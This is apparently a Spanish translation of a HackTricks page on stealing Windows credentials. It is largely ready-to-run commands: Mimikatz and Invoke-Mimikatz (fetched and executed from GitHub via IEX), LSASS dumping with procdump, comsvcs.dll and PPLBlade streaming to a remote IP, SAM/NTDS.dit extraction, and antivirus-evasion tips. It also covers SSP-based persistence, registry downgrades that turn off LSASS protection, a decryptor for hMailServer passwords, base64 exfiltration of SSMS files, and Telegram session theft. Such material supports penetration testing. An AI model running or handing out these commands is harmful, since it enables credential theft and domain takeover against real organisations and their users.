# <span class="translation-source-anchor" id="stealing-windows-credentials"></span>Robar credenciales de Windows

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="credentials-mimikatz"></span>Credenciales con Mimikatz

```bash
#Elevate Privileges to extract the credentials
privilege::debug #This should give am error if you are Admin, butif it does, check if the SeDebugPrivilege was removed from Admins
token::elevate
#Extract from lsass (memory)
sekurlsa::logonpasswords
#Extract from lsass (service)
lsadump::lsa /inject
#Extract from SAM
lsadump::sam
#One liner
mimikatz "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"
```

**Descubre otras cosas que Mimikatz puede hacer en** [**esta página**](credentials-mimikatz.md).

### <span class="translation-source-anchor" id="invoke-mimikatz"></span>Invocar-Mimikatz

```bash
IEX (New-Object System.Net.Webclient).DownloadString('https://raw.githubusercontent.com/clymb3r/PowerShell/master/Invoke-Mimikatz/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -DumpCreds #Dump creds from memory
Invoke-Mimikatz -Command '"privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"'
```

[**Infórmate aquí sobre algunas posibles medidas de protección de credenciales.**](credentials-protections.md) **Estas medidas pueden impedir que Mimikatz extraiga algunas credenciales.**

## <span class="translation-source-anchor" id="credentials-with-meterpreter"></span>Credenciales con Meterpreter

Usa el [**complemento de credenciales**](https://github.com/carlospolop/MSF-Credentials) **que** he creado para **buscar contraseñas y hashes** dentro de la víctima.

```bash
#Credentials from SAM
post/windows/gather/smart_hashdump
hashdump

#Using kiwi module
load kiwi
creds_all
kiwi_cmd "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam"

#Using Mimikatz module
load mimikatz
mimikatz_command -f "sekurlsa::logonpasswords"
mimikatz_command -f "lsadump::lsa /inject"
mimikatz_command -f "lsadump::sam"
```

## <span class="translation-source-anchor" id="bypassing-av"></span>Eludir el antivirus

### Procdump + Mimikatz

Como **Procdump de** [**SysInternals** ](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite)**es una herramienta legítima de Microsoft**, Defender no lo detecta.\
Puedes usar esta herramienta para **volcar el proceso lsass**, **descargar el volcado** y **extraer** las **credenciales localmente** del volcado.

También podrías usar [SharpDump](https://github.com/GhostPack/SharpDump).

```bash:Dump lsass
#Local
C:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
#Remote, mount https://live.sysinternals.com which contains procdump.exe
net use Z: https://live.sysinternals.com
Z:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
# Get it from webdav
\\live.sysinternals.com\tools\procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

```c:Extract credentials from the dump
//Load the dump
mimikatz # sekurlsa::minidump lsass.dmp
//Extract credentials
mimikatz # sekurlsa::logonPasswords
```

Este proceso se realiza automáticamente con [SprayKatz](https://github.com/aas-n/spraykatz): `./spraykatz.py -u H4x0r -p L0c4L4dm1n -t 192.168.1.0/24`

**Nota**: Algunos **antivirus** pueden **detectar** como **malicioso** el uso de **procdump.exe para volcar lsass.exe**, esto se debe a que **detectan** las cadenas **«procdump.exe» y «lsass.exe»**. Por eso es **más sigiloso** **pasar** como **argumento** el **PID** de lsass.exe a procdump **en lugar de** el **nombre lsass.exe.**

### <span class="translation-source-anchor" id="dumping-lsass-with-comsvcsdll"></span>Volcar lsass con **comsvcs.dll**

Una DLL llamada **comsvcs.dll** , ubicada en `C:\Windows\System32`, se encarga de **volcar la memoria de los procesos** en caso de que se produzca un fallo. Esta DLL incluye una **función** llamada **`MiniDumpW`**, diseñada para ejecutarse mediante `rundll32.exe`.\
No importa usar los dos primeros argumentos, pero el tercero se divide en tres componentes. El primer componente es el ID del proceso que se volcará; la ubicación del archivo de volcado es el segundo, y el tercero debe ser exactamente la palabra **full**. No hay opciones alternativas.\
Tras analizar estos tres componentes, la DLL crea el archivo de volcado y transfiere a este la memoria del proceso especificado.\
Es posible utilizar **comsvcs.dll** para volcar el proceso lsass, lo que elimina la necesidad de cargar y ejecutar procdump. Este método se describe detalladamente en [https://en.hackndo.com/remote-lsass-dump-passwords/](https://en.hackndo.com/remote-lsass-dump-passwords).<sup>[[9]](#references)</sup>

Para ejecutarlo, se utiliza el siguiente comando:

```bash
rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump <lsass pid> lsass.dmp full
```

**Puedes automatizar este proceso con** [**lssasy**](https://github.com/Hackndo/lsassy).

**Invocación basada en ordinal:** `rundll32.exe` puede invocar la misma exportación de `comsvcs.dll` usando `#+000024` en lugar de especificar `MiniDump`. En el caso descrito, `tasklist` y `find` identificaron el PID de LSASS. Esto cambia la línea de comandos, no el acceso necesario para volcar LSASS. El archivo de salida no necesita tener la extensión `.dmp`.<sup>[[19]](#references)</sup>

```cmd
rundll32.exe C:\Windows\System32\comsvcs.dll,#+000024 <lsass_pid> C:\Windows\Temp\lsass.dmp full
```

### <span class="translation-source-anchor" id="dumping-lsass-with-task-manager"></span>**Volcado de lsass con el Administrador de tareas**

1. Haz clic con el botón derecho en la barra de tareas y haz clic en Administrador de tareas
2. Haz clic en Más detalles
3. Busca el proceso «Local Security Authority Process» en la pestaña Procesos
4. Haz clic con el botón derecho en el proceso «Local Security Authority Process» y haz clic en «Crear archivo de volcado».

### <span class="translation-source-anchor" id="dumping-lsass-with-procdump"></span>Volcado de lsass con procdump

[Procdump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) es un binario firmado por Microsoft que forma parte de la suite [sysinternals](https://docs.microsoft.com/en-us/sysinternals/).

Un volcado de memoria de un sistema completo ya existente, o una copia comprimida en una carpeta de usuario accesible, puede conservar material de credenciales para su análisis sin conexión. Los nombres de archivo como `MEMORY.DMP` y `MEMORY.7z` son solo indicios para la revisión: verifica su procedencia y acceso, y no des por sentado que contienen credenciales utilizables o actuales.

```
Get-Process -Name LSASS
.\procdump.exe -ma 608 lsass.dmp
```

## <span class="translation-source-anchor" id="offline-credential-extraction-from-vm-snapshots"></span>Extracción de credenciales sin conexión a partir de instantáneas de VM

Una copia de seguridad legible de una VM puede contener una **imagen de memoria del huésped** guardada, incluso sin acceso al huésped en ejecución ni a LSASS. En VMware, identifica los metadatos de la instantánea `.vmsn` y su archivo complementario `.vmem`, si está presente; no confundas ninguno de ellos con una imagen de disco `.vmdk`. `VMkatz` analiza entradas de instantáneas o directorios de VM y puede recuperar [credenciales de sesiones de inicio de sesión de Windows](credentials-mimikatz.md), como hashes y tickets, a partir de la memoria del huésped. También puede inspeccionar discos virtuales en busca de material SAM/LSA. El requisito previo es tener acceso a los archivos de copia de seguridad, no contar con derechos de depuración en la VM activa.<sup>[[17]](#references)[[18]](#references)</sup>

```bash
vmkatz snapshot.vmsn
vmkatz --disk disk.vmdk snapshot.vmsn   # Resolve paged-out data when a disk is available
vmkatz /path/to/vm-directory/          # Discover supported VM files
```

El ejemplo de Checkpoint recuperó un hash NT del Administrador **local** a partir de una instantánea de una VM independiente. Solo se autenticó en el dominio después de verificar por separado que se reutilizaba la contraseña; un hash local de una copia de seguridad no es por sí mismo una credencial de dominio. En un host con memoria limitada, VMkatz puede analizar y liberar páginas de forma incremental, pero aun así puede ser preferible copiar la instantánea a un host de análisis con más capacidad.<sup>[[17]](#references)[[18]](#references)</sup>

## <span class="translation-source-anchor" id="dumpin-lsass-with-pplblade"></span>Volcado de lsass con PPLBlade

[**PPLBlade**](https://github.com/tastypepperoni/PPLBlade) es una herramienta para volcar procesos protegidos que permite ofuscar los volcados de memoria y transferirlos a estaciones de trabajo remotas sin guardarlos en el disco.

**Funciones principales**:

1. Eludir la protección PPL
2. Ofuscar archivos de volcado de memoria para evadir los mecanismos de detección de Defender basados en firmas
3. Subida de volcados de memoria mediante los métodos de carga RAW y SMB sin escribirlos en el disco (volcado sin archivos)

```bash
PPLBlade.exe --mode dump --name lsass.exe --handle procexp --obfuscate --dumpmode network --network raw --ip 192.168.1.17 --port 1234
```

## <span class="translation-source-anchor" id="lalsdumper--ssp-based-lsass-dumping-without-minidumpwritedump"></span>LalsDumper: volcado de LSASS basado en SSP sin MiniDumpWriteDump

Ink Dragon distribuye un volcado en tres etapas llamado **LalsDumper** que nunca llama a `MiniDumpWriteDump`, por lo que los hooks de EDR en esa API nunca se activan:<sup>[[3]](#references)</sup>

1. **Cargador de la etapa 1 (`lals.exe`)** : busca en `fdp.dll` un marcador de posición formado por 32 caracteres `d` en minúscula, lo sobrescribe con la ruta absoluta a `rtu.txt`, guarda la DLL parcheada como `nfdp.dll` y llama a `AddSecurityPackageA("nfdp","fdp")`. Esto obliga a **LSASS** a cargar la DLL maliciosa como un nuevo proveedor de compatibilidad con seguridad (SSP).
2. **Etapa 2 dentro de LSASS** : cuando LSASS carga `nfdp.dll`, la DLL lee `rtu.txt`, aplica XOR a cada byte con `0x20` y asigna el blob decodificado en memoria antes de transferir la ejecución.
3. **Volcador de la etapa 3** : la carga útil asignada vuelve a implementar la lógica de MiniDump mediante **llamadas al sistema directas** , resueltas a partir de nombres de API hashados (`seed = 0xCD7815D6; h ^= (ch + ror32(h,8))`). Una exportación específica llamada `Tom` abre `%TEMP%\<pid>.ddt`, transmite un volcado comprimido de LSASS al archivo y cierra el identificador para que la exfiltración pueda realizarse más tarde.

Notas para la búsqueda:

* Mantén `lals.exe`, `fdp.dll`, `nfdp.dll` y `rtu.txt` en el mismo directorio. La etapa 1 reemplaza el marcador de posición codificado de forma fija por la ruta absoluta a `rtu.txt`, por lo que separarlos rompe la cadena.
* El registro se realiza añadiendo `nfdp` a `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages`. Puedes establecer ese valor tú mismo para que LSASS vuelva a cargar el SSP en cada arranque.
* Los archivos `%TEMP%\*.ddt` son volcados comprimidos. Descomprímelos localmente y luego procésalos con Mimikatz/Volatility para extraer credenciales.
* Ejecutar `lals.exe` requiere derechos de administrador/SeTcb para que `AddSecurityPackageA` se ejecute correctamente; una vez que la llamada devuelve el control, LSASS carga de forma transparente el SSP malicioso y ejecuta la etapa 2.
* Eliminar la DLL del disco no la expulsa de LSASS. Elimina la entrada del registro y reinicia LSASS (reinicia el equipo), o déjala para mantener la persistencia a largo plazo.

## CrackMapExec

### <span class="translation-source-anchor" id="dump-sam-hashes"></span>Volcar los hashes SAM

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --sam
```

### <span class="translation-source-anchor" id="dump-lsa-secrets"></span>Volcar los secretos de LSA

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --lsa
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-from-target-dc"></span>Volcar el archivo NTDS.dit del controlador de dominio objetivo

```
cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds
#~ cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds vss
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-password-history-from-target-dc"></span>Volcar el historial de contraseñas de NTDS.dit del controlador de dominio objetivo

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-history
```

### <span class="translation-source-anchor" id="show-the-pwdlastset-attribute-for-each-ntdsdit-account"></span>Mostrar el atributo pwdLastSet de cada cuenta de NTDS.dit

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-pwdLastSet
```

## <span class="translation-source-anchor" id="stealing-sam--system"></span>Robo de SAM y SYSTEM

Estos archivos deben estar **ubicados** en _C:\windows\system32\config\SAM_ y _C:\windows\system32\config\SYSTEM._ Pero **no puedes simplemente copiarlos de forma habitual** porque están protegidos.

### <span class="translation-source-anchor" id="from-registry"></span>Desde el Registro

La forma más sencilla de robar esos archivos es obtener una copia del Registro:

```
reg save HKLM\sam sam
reg save HKLM\system system
reg save HKLM\security security
```

**Descarga** esos archivos en tu máquina Kali y **extrae los hashes** usando:

```
samdump2 SYSTEM SAM
impacket-secretsdump -sam sam -security security -system system LOCAL
```

### <span class="translation-source-anchor" id="volume-shadow-copy"></span>Copia de sombra de volumen

Puedes copiar archivos protegidos mediante este servicio. Necesitas ser administrador.

Para conocer otro flujo de trabajo que utiliza instantáneas ya expuestas en un recurso compartido de red legible, consulta [Versiones anteriores de SMB](../../network-services-pentesting/pentesting-smb/#read-previous-versions-exposed-by-a-share).

#### <span class="translation-source-anchor" id="using-vssadmin"></span>Uso de vssadmin

El binario vssadmin solo está disponible en las versiones de Windows Server.

```bash
vssadmin create shadow /for=C:
#Copy SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SAM C:\Extracted\SAM
#Copy SYSTEM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SYSTEM C:\Extracted\SYSTEM
#Copy ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\ntds\ntds.dit C:\Extracted\ntds.dit

# You can also create a symlink to the shadow copy and access it
mklink /d c:\shadowcopy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
```

Pero puedes hacer lo mismo desde **PowerShell**. Este es un ejemplo de **cómo copiar el archivo SAM** (el disco duro utilizado es «C:» y se guarda en C:\users\Public), pero puedes usarlo para copiar cualquier archivo protegido:

```bash
$service=(Get-Service -name VSS)
if($service.Status -ne "Running"){$notrunning=1;$service.Start()}
$id=(gwmi -list win32_shadowcopy).Create("C:\","ClientAccessible").ShadowID
$volume=(gwmi win32_shadowcopy -filter "ID='$id'")
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\sam" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\system" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\ntds\ntds.dit" C:\Users\Public
$volume.Delete();if($notrunning -eq 1){$service.Stop()}
```

Código del libro: [https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)<sup>[[7]](#references)</sup>

### Invoke-NinjaCopy

Por último, también puedes usar el [**script de PowerShell Invoke-NinjaCopy**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-NinjaCopy.ps1) para hacer una copia de SAM, SYSTEM y ntds.dit.

```bash
Invoke-NinjaCopy.ps1 -Path "C:\Windows\System32\config\sam" -LocalDestination "c:\copy_of_local_sam"
```

## <span class="translation-source-anchor" id="active-directory-credentials---ntdsdit"></span>**Credenciales de Active Directory - NTDS.dit**

El archivo **NTDS.dit** se conoce como el corazón de **Active Directory** y contiene datos fundamentales sobre los objetos de usuario, los grupos y sus pertenencias. Aquí se almacenan los **hashes de contraseñas** de los usuarios del dominio. Este archivo es una base de datos **Extensible Storage Engine (ESE)** y se encuentra en **_%SystemRoom%/NTDS/ntds.dit_**.

Esta base de datos contiene tres tablas principales:

- **Tabla de datos**: Esta tabla almacena información sobre objetos como usuarios y grupos.
- **Tabla de vínculos**: Registra relaciones, como las pertenencias a grupos.
- **Tabla SD**: Aquí se almacenan los **descriptores de seguridad** de cada objeto, lo que garantiza la seguridad y el control de acceso de los objetos almacenados.

La investigación de Christoffer Andersson sobre la capa de base de datos documenta estas tablas y su comportamiento según la versión con más detalle.<sup>[[8]](#references)</sup>

Windows usa _Ntdsa.dll_ para interactuar con ese archivo, y este es utilizado por _lsass.exe_. Entonces, una **parte** del archivo **NTDS.dit** podría encontrarse **dentro de la memoria de `lsass`** (probablemente puedas encontrar los datos a los que se accedió más recientemente gracias a la mejora del rendimiento que proporciona una **caché**).

#### <span class="translation-source-anchor" id="decrypting-the-hashes-inside-ntdsdit"></span>Descifrado de los hashes dentro de NTDS.dit

El hash se cifra tres veces:

1. Descifra la clave de cifrado de contraseñas (**PEK**) usando la **BOOTKEY** y **RC4**.
2. Descifra el **hash** usando **PEK** y **RC4**.
3. Descifra el **hash** usando **DES**.

El **PEK** tiene el **mismo valor en todos los controladores de dominio**, pero está **cifrado** dentro de **NTDS.dit** con la **BOOTKEY** específica del controlador de dominio, obtenida de su subárbol **SYSTEM** . Por lo tanto, para extraer credenciales se necesitan tanto **NTDS.dit** como **SYSTEM** (`C:\Windows\System32\config\SYSTEM`).

Una [técnica independiente de redirección de la tabla de identificadores del kernel](../../binary-exploitation/windows-kernel-exploitation/file-handle-table-object-redirection.md) puede copiar un objeto de archivo NTDS ya abierto sin VSS, pero requiere una primitiva arbitraria de lectura/escritura del kernel en el controlador de dominio.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="copying-ntdsdit-using-ntdsutil"></span>Copiar NTDS.dit usando Ntdsutil

Disponible desde Windows Server 2008.

```bash
ntdsutil "ac i ntds" "ifm" "create full c:\copy-ntds" quit quit
```

También puedes usar el truco de [**copia sombra de volumen**](#stealing-sam-and-system) para copiar el archivo **ntds.dit** . Recuerda que también necesitarás una copia del **archivo SYSTEM** (de nuevo, [**extráelo del registro o usa el truco de la copia sombra de volumen**](#stealing-sam-and-system)).

### <span class="translation-source-anchor" id="extracting-hashes-from-ntdsdit"></span>**Extraer hashes de NTDS.dit**

Una vez que hayas **obtenido** los archivos **NTDS.dit** y **SYSTEM** , puedes usar herramientas como _secretsdump.py_ para **extraer los hashes**:

```bash
secretsdump.py LOCAL -ntds ntds.dit -system SYSTEM -outputfile credentials.txt
```

También puedes **extraerlos automáticamente** con una cuenta válida de administrador del dominio:

```
secretsdump.py -just-dc-ntlm <DOMAIN>/<USER>@<DOMAIN_CONTROLLER>
```

Para archivos **NTDS.dit grandes** , se recomienda extraerlos con [gosecretsdump](https://github.com/c-sto/gosecretsdump).

Por último, también puedes usar el **módulo de Metasploit**: _post/windows/gather/credentials/domain_hashdump_ o **mimikatz** `lsadump::lsa /inject`

### <span class="translation-source-anchor" id="extracting-domain-objects-from-ntdsdit-to-an-sqlite-database"></span>**Extraer objetos del dominio de NTDS.dit a una base de datos SQLite**

Los objetos de NTDS se pueden extraer a una base de datos SQLite con [ntdsdotsqlite](https://github.com/almandin/ntdsdotsqlite). Se extraen no solo secretos, sino también los objetos completos y sus atributos, para poder extraer más información cuando ya se ha obtenido el archivo NTDS.dit sin procesar.

```
ntdsdotsqlite ntds.dit -o ntds.sqlite --system SYSTEM.hive
```

El subárbol `SYSTEM` es opcional, pero permite descifrar secretos (hashes NT y LM, credenciales suplementarias como contraseñas en texto claro, claves de Kerberos o de confianza, e historiales de contraseñas NT y LM). Además de otra información, se extraen los siguientes datos: cuentas de usuario y de equipo con sus hashes, indicadores UAC, marcas de tiempo del último inicio de sesión y del cambio de contraseña, descripciones de las cuentas, nombres, UPN, SPN, grupos y pertenencias recursivas, árbol de unidades organizativas y pertenencias, dominios de confianza con tipos, direcciones y atributos de confianza...

## Lazagne

Descarga el binario desde [aquí](https://github.com/AlessandroZ/LaZagne/releases). Puedes usar este binario para extraer credenciales de varios programas.

```
lazagne.exe all
```

## <span class="translation-source-anchor" id="other-tools-for-extracting-credentials-from-sam-and-lsass"></span>Otras herramientas para extraer credenciales de SAM y LSASS

### Windows Credentials Editor (WCE)

Esta herramienta se puede usar para extraer credenciales de la memoria. Descárgala desde: [http://www.ampliasecurity.com/research/windows-credentials-editor/](https://www.ampliasecurity.com/research/windows-credentials-editor/)

### fgdump

Extraer credenciales del archivo SAM

```
You can find this binary inside Kali, just do: locate fgdump.exe
fgdump.exe
```

### PwDump

Extraer credenciales del archivo SAM

```
You can find this binary inside Kali, just do: locate pwdump.exe
PwDump.exe -o outpwdump -x 127.0.0.1
type outpwdump
```

### PwDump7

Descárgalo desde:[ http://www.tarasco.org/security/pwdump_7](http://www.tarasco.org/security/pwdump_7) y simplemente **ejecútalo** ; se extraerán las contraseñas.

## <span class="translation-source-anchor" id="mining-idle-rdp-sessions-and-weakening-security-controls"></span>Extracción de datos de sesiones RDP inactivas y debilitamiento de los controles de seguridad

El RAT FinalDraft de Ink Dragon incluye una tarea `DumpRDPHistory` cuyas técnicas son útiles para cualquier equipo de red team:<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="dumprdphistory-style-telemetry-collection"></span>Recopilación de telemetría al estilo de DumpRDPHistory

* **Objetivos RDP salientes** : analiza cada subárbol de usuario en `HKU\<SID>\SOFTWARE\Microsoft\Terminal Server Client\Servers\*`. Cada subclave almacena el nombre del servidor, `UsernameHint` y la marca de tiempo de la última escritura. Puedes replicar la lógica de FinalDraft con PowerShell:

  ```powershell
  Get-ChildItem HKU:\ | Where-Object { $_.Name -match "S-1-5-21" } | ForEach-Object {
      Get-ChildItem "${_.Name}\SOFTWARE\Microsoft\Terminal Server Client\Servers" -ErrorAction SilentlyContinue |
        ForEach-Object {
            $server = Split-Path $_.Name -Leaf
            $user = (Get-ItemProperty $_.Name).UsernameHint
            "OUT:$server:$user:$((Get-Item $_.Name).LastWriteTime)"
        }
  }
  ```

* **Indicios de RDP entrante** : consulta el registro `Microsoft-Windows-TerminalServices-LocalSessionManager/Operational` para buscar los ID de evento **21** (inicio de sesión correcto) y **25** (desconexión) y determinar quién administró el equipo:

  ```powershell
  Get-WinEvent -LogName "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational" \
    | Where-Object { $_.Id -in 21,25 } \
    | Select-Object TimeCreated,@{n='User';e={$_.Properties[1].Value}},@{n='IP';e={$_.Properties[2].Value}}
  ```

Una vez que sepas qué administrador del dominio se conecta con regularidad, vuelca LSASS (con LalsDumper/Mimikatz) mientras su sesión **desconectada** siga existiendo. La alternativa CredSSP + NTLM deja su verificador y sus tokens en LSASS, que luego se pueden reproducir a través de SMB/WinRM para obtener `NTDS.dit` o establecer persistencia en controladores de dominio.

### <span class="translation-source-anchor" id="registry-downgrades-targeted-by-finaldraft"></span>Degradaciones del registro de Windows como objetivo de FinalDraft

El mismo implante también manipula varias claves del registro para facilitar el robo de credenciales:<sup>[[3]](#references)</sup>

```cmd
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 1 /f
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DSRMAdminLogonBehavior /t REG_DWORD /d 2 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f
```

* `DisableRestrictedAdmin=1` deshabilita Restricted Admin para el RDP entrante; **no** habilita el pass-the-hash mediante ese modo. Establecer el valor en `0` permite usar Restricted Admin en el destino, pero el cliente debe solicitar `/RestrictedAdmin` o usar una directiva que requiera Restricted Admin.<sup>[[14]](#references)</sup> Un hash por sí solo no otorga derechos de administrador remoto; consulta los [requisitos de autenticación de RDP](../../network-services-pentesting/pentesting-rdp.md).<sup>[[15]](#references)</sup>
* `LocalAccountTokenFilterPolicy=1` deshabilita el filtrado de tokens de UAC, de modo que los administradores locales obtienen tokens sin restricciones a través de la red.
* `DSRMAdminLogonBehavior=2` permite que el administrador de DSRM inicie sesión mientras el controlador de dominio está en línea, lo que da a los atacantes otra cuenta integrada con privilegios elevados.
* `RunAsPPL=0` elimina las protecciones PPL de LSASS y facilita enormemente el acceso a la memoria a herramientas de volcado como LalsDumper.

## <span class="translation-source-anchor" id="hmailserver-configuration-credentials-post-compromise"></span>Credenciales de configuración de hMailServer (tras la vulneración)

Comprueba los archivos de configuración exactos `C:\Program Files\hMailServer\Bin\hMailServer.ini`, `C:\Program Files (x86)\hMailServer\Bin\hMailServer.ini` y `C:\ProgramData\hMailServer\hMailServer.ini` según la estructura de instalación. Un valor `[Security] AdministratorPassword=` legible y no vacío es un hash de la contraseña de administración de hMailServer; no es evidencia de una contraseña de administrador de Windows. Si se recupera esa credencial, cualquier salto a una cuenta de Windows requiere verificar de forma independiente que se reutiliza la contraseña y que la cuenta tiene derechos de inicio de sesión.

En las instalaciones que usan una base de datos SQL CE, el valor independiente `[Database] Password=` del INI protege la base de datos. En las instalaciones heredadas, este valor se cifra con Blowfish mediante la clave estática `THIS_KEY_IS_NOT_SECRET` y cambios de endianidad en palabras de 4 bytes. Usa la cadena hexadecimal del INI con este fragmento de Python:<sup>[[2]](#references)</sup>

Primero confirma que la cuenta actual puede leer **tanto** el INI como la base de datos SQL CE `.sdf` correspondiente. La contraseña del INI protege la base de datos; es distinta de los hashes de las cuentas de correo almacenados en ella. Inspecciona o actualiza una **copia** de una base de datos en uso, nunca el archivo activo.

```python
from Crypto.Cipher import Blowfish
import binascii

def swap4(data):
    return b"".join(data[i:i+4][::-1] for i in range(0, len(data), 4))
enc_hex = "HEX_FROM_HMAILSERVER_INI"
enc = binascii.unhexlify(enc_hex)
key = b"THIS_KEY_IS_NOT_SECRET"
plain = swap4(Blowfish.new(key, Blowfish.MODE_ECB).decrypt(swap4(enc))).rstrip(b"\x00")
print(plain.decode())
```

Con la contraseña en texto claro, copia la base de datos SQL CE para evitar bloqueos de archivo, carga el proveedor de 32 bits y, si es necesario, actualiza la base de datos antes de consultar los hashes:

```powershell
Copy-Item "C:\Program Files (x86)\hMailServer\Database\hMailServer.sdf" C:\Windows\Temp\
Add-Type -Path "C:\Program Files (x86)\Microsoft SQL Server Compact Edition\v4.0\Desktop\System.Data.SqlServerCe.dll"
$engine = New-Object System.Data.SqlServerCe.SqlCeEngine("Data Source=C:\Windows\Temp\hMailServer.sdf;Password=[DBPASS]")
$engine.Upgrade("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf")
$conn = New-Object System.Data.SqlServerCe.SqlCeConnection("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf;Password=[DBPASS]"); $conn.Open()
$cmd = $conn.CreateCommand(); $cmd.CommandText = "SELECT accountaddress,accountpassword FROM hm_accounts"; $cmd.ExecuteReader()
```

La columna `accountpassword` usa el formato de hash de hMailServer (modo `1421` de hashcat). Una contraseña de correo descifrada solo permite saltar a un usuario de Windows si esa contraseña se reutiliza en una cuenta local o de dominio y dicha cuenta tiene los derechos de inicio de sesión remoto necesarios.

## <span class="translation-source-anchor" id="lsa-logon-callback-interception-lsaaplogonuserex2"></span>Intercepción de la devolución de llamada de inicio de sesión de LSA (LsaApLogonUserEx2)

Algunas herramientas capturan **contraseñas de inicio de sesión en texto claro** interceptando la devolución de llamada de inicio de sesión de LSA `LsaApLogonUserEx2`. La idea es interceptar o envolver la devolución de llamada del paquete de autenticación para capturar las credenciales **durante el inicio de sesión** (antes del hash) y, luego, escribirlas en el disco o devolvérselas al operador. Esto suele implementarse mediante un auxiliar que se inyecta en LSA o se registra en este y que, después, registra cada inicio de sesión interactivo o de red correcto con el nombre de usuario, el dominio y la contraseña.<sup>[[1]](#references)</sup>

Notas operativas:
- Se requieren permisos de administrador local o SYSTEM para cargar el auxiliar en la ruta de autenticación.
- Las credenciales capturadas solo aparecen cuando se produce un inicio de sesión (interactivo, RDP, de servicio o de red, según el enlace).

## <span class="translation-source-anchor" id="ssms-saved-connection-credentials-sqlstudiobin"></span>Credenciales de conexión guardadas en SSMS (sqlstudio.bin)

SQL Server Management Studio (SSMS) almacena la información de conexión guardada en un archivo `sqlstudio.bin` por usuario. Herramientas específicas de volcado pueden analizar el archivo y recuperar las credenciales SQL guardadas. En los shells que solo devuelven la salida de los comandos, el archivo suele exfiltrarse codificándolo en Base64 e imprimiéndolo en stdout.<sup>[[1]](#references)</sup>

```cmd
certutil -encode sqlstudio.bin sqlstudio.b64
type sqlstudio.b64
```

En el lado del operador, reconstruye el archivo y ejecuta la herramienta de volcado localmente para recuperar las credenciales:

```bash
base64 -d sqlstudio.b64 > sqlstudio.bin
```

## <span class="translation-source-anchor" id="browser-session-and-cookie-theft-via-chrome-devtools-protocol"></span>Robo de sesiones y cookies del navegador mediante el protocolo Chrome DevTools

{{#ref}}
../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md#enabling-cdp-inside-a-live-chromium-process
{{#endref}}

## <span class="translation-source-anchor" id="telegram-desktop-tdata-session-theft"></span>Robo de sesiones de Telegram Desktop mediante `tdata`

Telegram Desktop guarda la autorización y el estado de la cuenta en su directorio **`tdata`** . Una sesión copiada puede cargarse con herramientas compatibles para autenticarse sin la contraseña de la cuenta mientras la autorización siga siendo válida; si el cifrado de los datos locales está habilitado, quien roba la sesión también necesita el código de acceso. Una sesión autenticada puede exponer datos de identidad, información de diálogos y membresías, mensajes y archivos multimedia descargables.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-and-acquisition"></span>Descubrimiento y adquisición

Buscar tanto en diseños instalados como portátiles; los nombres de los paquetes de Microsoft Store varían, así que enumere los directorios de paquetes que contengan `TelegramMessenge` e inspeccione su subárbol `LocalCache\Roaming`.<sup>[[10]](#references)</sup>

```powershell
# Standard Telegram Desktop installation
$env:APPDATA + '\Telegram Desktop\tdata'

# Microsoft Store packages
Get-ChildItem "$env:LOCALAPPDATA\Packages" -Directory |
  Where-Object Name -Like '*TelegramMessenge*' |
  ForEach-Object { Get-ChildItem "$($_.FullName)\LocalCache\Roaming" -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue }

# Portable/nonstandard copies (expensive and noisy)
Get-ChildItem C:\ -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue
```

